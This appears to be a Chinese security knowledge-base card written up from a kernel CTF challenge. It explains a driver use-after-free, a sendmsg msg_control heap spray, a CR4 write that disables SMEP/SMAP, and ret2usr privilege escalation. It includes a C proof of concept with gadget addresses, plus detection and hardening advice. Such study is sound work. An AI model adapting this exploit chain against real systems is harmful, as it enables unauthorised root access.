---
id: binary-pwn-kernel-uaf-sendmsg-msg-control-call-hijack-cr4-ret2usr
title: 内核 chunk 池 UAF + sendmsg msg_control 堆喷：覆盖悬空 chunk 的 call_func/arg1，先写 CR4 关 SMEP/SMAP 再 ret2usr
type: scenario
domain: binary
path: binary/pwn/kernel
technique: uaf-sendmsg-msg-control-call-hijack-cr4-ret2usr
tags:
- linux-kernel
- uaf
- heap-spray
- sendmsg
- msg-control
- function-pointer
- cr4
- ret2usr
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1192
  verified_at: '2026-12-13T22:08:07+08:00'
  notes: 已对照原文与全部50张截图核对：chunk 池 add/delete/call 逻辑、copy_to_user 泄露、msg_control 堆喷、两阶段 CR4 与 ret2usr EXP 均一致；原文未贴 level4 成功回显，卡中已注明。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-uaf-sendmsg-msg-control-call-hijack-cr4-ret2usr/
draft: false
kb_aliases:
- sendmsg 堆喷
- msg_control 堆喷
- 内核 UAF 函数指针劫持
- call_func 覆盖
- chunk 池 UAF
- CR4 关 SMEP ret2usr
---

## 一句话结论

内核驱动维护固定大小的 chunk 池（add/delete/call），`delete` 只 `kfree` 不把 `pool[idx]` 置空、`call` 从 chunk 的 `call_func` 字段取函数指针并以 `arg1` 为参数调用；攻击者先用默认的 `copy_to_user` 泄露内核指针得到基址，再用 `sendmsg` 的 `msg_control` 让内核 `kmalloc(96)` 并拷贝用户可控内容，回收悬空 chunk 覆盖 `arg1`/`call_func`：第一次调用内核 gadget 把 `CR4` 写成 `0x6f0` 关闭 SMEP/SMAP，第二次把 `call_func` 改成用户态提权函数，`ret2usr` 执行 `commit_creds(prepare_kernel_cred(0))` 拿到 root。

## 原理

- **UAF**：驱动 `delete` 分支对 `pool[idx]` 执行 `kfree(ptr)` 后不清空指针，`pool[idx]` 成为悬空指针；`call` 分支仍可从该指针读取 `call_func`/`arg1` 并调用。
- **函数指针调用**：chunk 结构约 0x48 字节（`kmalloc-96`），`call_func` 在偏移 `0x40`、`arg1` 在偏移 `0x38`；`call` 实际执行 `call_func(arg1, chunk, 0x48)`，即 `rdi=arg1`、`rsi=chunk`。默认 `add` 把 `call_func` 设为 `copy_to_user`、`arg1` 设为用户缓冲区指针，因此 `call` 会把 chunk 内容（含 `call_func` 指针）拷回用户态，用于泄露内核地址。
- **sendmsg 堆喷**：`sendmsg` 在发送前把用户提供的 `msg_control` 按 `msg_controllen` 大小 `kmalloc` 并拷贝到内核；把 `msg_controllen` 设为 96、`msg_control` 指向 96 字节用户缓冲区，就能让内核分配同尺寸对象并填入完全可控的内容，正好复用刚释放的 `kmalloc-96` chunk。
- **两阶段调用**：
  1. 在喷喷缓冲的 `arg1`（0x38）放 `0x6f0`、`call_func`（0x40）放内核 gadget `push rbp; mov rbp,rsp; mov cr4,rdi; pop rbp; ret`；`call` 触发后 `CR4=0x6f0`，清掉 SMEP（bit20）与 SMAP（bit21），gadget 正常返回驱动。
  2. 再次 UAF + 堆喷，把 `call_func` 改成用户态函数 `templine`；`call` 进入用户页执行 `commit_creds(prepare_kernel_cred(0))`，再 `swapgs; iretq` 带保存的 CS/SS/RSP/RFLAGS 返回用户态 shell。
- **为什么成立**：SMEP 阻止 Ring0 执行用户页、SMAP 阻止 Ring0 访问用户数据；`CR4` 是内核可写的控制寄存器，内核 ROP/gadget 写 `CR4` 是合法操作，清零相应位后保护失效，`ret2usr` 即可执行用户态提权代码。

## 触发条件

- 内核模块提供 `add/delete/call` 类对象池且 `delete` 后不置空指针（UAF）；对象大小落在 `kmalloc-96` 等可由 `sendmsg` 命中的缓存。
- 能通过默认 `copy_to_user` 或其他读接口泄露内核基址（KASLR 开启时需要）。
- 驱动允许以用户可控参数调用函数指针（或可覆盖的 callback）。
- 目标内核允许 `sendmsg` 的 `msg_control` 分配（普通 socket 即可）；SMEP/SMAP 需被 CR4 gadget 关闭；KPTI 开启时返回用户态需额外处理（trampoline 或关闭 PTI）。

## 利用步骤

1. `add(s)` 创建 chunk，`delete(0)` 释放但不置空，`call(0)` 借默认 `copy_to_user` 把 chunk 内容读回；从 `s[8]`（偏移 0x40 的 `call_func`）减去已知偏移得到内核基址。
2. 建立 UDP socket，准备 96 字节 `msg_control` 缓冲：`buff[0x38]=0x6f0`、`buff[0x40]=calc(cr4_gadget)`；`msg_controllen=96`、`msg_name` 指向本地地址。
3. 循环 `sendmsg` 大量喷喷，回收悬空 chunk；`call(0)` 触发 `cr4_gadget(0x6f0, chunk, 0x48)`，关闭 SMEP/SMAP。
4. 再次 `add`/`delete` 制造 UAF，把喷喷缓冲的 `buff[0x40]` 改成用户态 `templine` 地址，重新 `sendmsg` 喷喷后 `call(1)`。
5. `templine` 在 Ring0 执行 `commit_creds(prepare_kernel_cred(0))`，保存并恢复用户态寄存器后 `swapgs; iretq` 返回，起 root shell。

## PoC

```c
// 泄露内核基址：默认 call_func = copy_to_user
add(s); delete(0); call(0);
base_addr = (void *)s[8] - 0x4d4680;   // 偏移按目标内核调整

// 第一次喷喷：CR4 = 0x6f0，关闭 SMEP/SMAP
char buff[96];
memset(buff, 0x43, sizeof buff);
*(unsigned long long *)(&buff[0x38]) = 0x6f0;
*(unsigned long long *)(&buff[0x40]) = calc(0xffffffff81070790); // push rbp; mov rbp,rsp; mov cr4,rdi; pop rbp; ret

struct msghdr msg = {0};
msg.msg_control = buff;
msg.msg_controllen = 96;
msg.msg_name = (caddr_t)&addr;
msg.msg_namelen = sizeof(addr);
for (int i = 0; i < 0x10000; i++) sendmsg(sockfd, &msg, 0);
call(0);

// 第二次喷喷：call_func 改成用户态提权函数
add(s); delete(1);
*(unsigned long long *)(&buff[0x40]) = (unsigned long long)&templine;
for (int i = 0; i < 0x10000; i++) sendmsg(sockfd, &msg, 0);
call(1);

void templine() {
    commit_creds(prepare_kernel_cred(0));
    asm("pushq %0; pushq %1; pushq %2; pushq %3; pushq $shell; pushq $0;"
        "swapgs; popq %%rbp; iretq;"
        :: "m"(user_ss), "m"(user_sp), "m"(user_rflags), "m"(user_cs));
}
```

## 变体与关联

- 同类 UAF + 堆喷劫持回调：`[[binary-pwn-kernel-babydriver-tty-struct-uaf-smep-rop]]`（tty_struct 重叠 + 伪造 tty_operations）、`[[binary-pwn-kernel-kmem-cache-uaf-encoded-callback-hijack]]`（同池对象复用 + encoded_cb 改写）。
- 堆喷原语：`sendmsg` 的 `msg_control`（本卡）；其他可用 `msg_msg`、`sk_buff`、`pipe_buffer`、`seq_operations`、`tty_struct` 等，见 `[[binary-pwn-kernel-cve-2021-22555-msg-msg-oob-double-free-pipe-ops-rop]]` 等。
- CR4 关保护：`[[binary-pwn-kernel-windows-smep-bypass-cr4-rop]]`、`[[binary-pwn-kernel-babydriver-tty-struct-uaf-smep-rop]]`；纯内核 ROP 路线见 `[[binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds]]`。
- 边界：`msg_control` 分配大小/缓存与内核版本相关；KASLR 下需先泄露；KPTI 开启时 `iretq` 返回用户态可能需 trampoline；原文未贴 level4 运行成功回显，偏移与 gadget 需按目标内核复现调整。

## 检测与防御

- 内核模块审计：`delete` 后必须把池指针置空（防 UAF）；对用户可控函数指针做白名单/类型校验。
- 开启 SMEP/SMAP/KASLR/KPTI、`CONFIG_SLAB_FREELIST_HARDENED`/`RANDOM`、`CONFIG_DEBUG_*` 与 KASAN；限制 `sendmsg` 大规模堆喷（EDR/沙箱）。
- 检测：进程短时间内大量 `sendmsg` 且 `msg_controllen` 固定、伴随对字符设备 `ioctl` 的 add/delete/call 序列；内核 oops 中出现函数指针指向用户地址（`unable to execute userspace code` 或 CR4 被改写）。
- 加固：内核控制流完整性（kCFI/CFI）、CR4 pinning（`native_write_cr4` 锁定 SMEP/SMAP 位）、最小化暴露的驱动 ioctl。
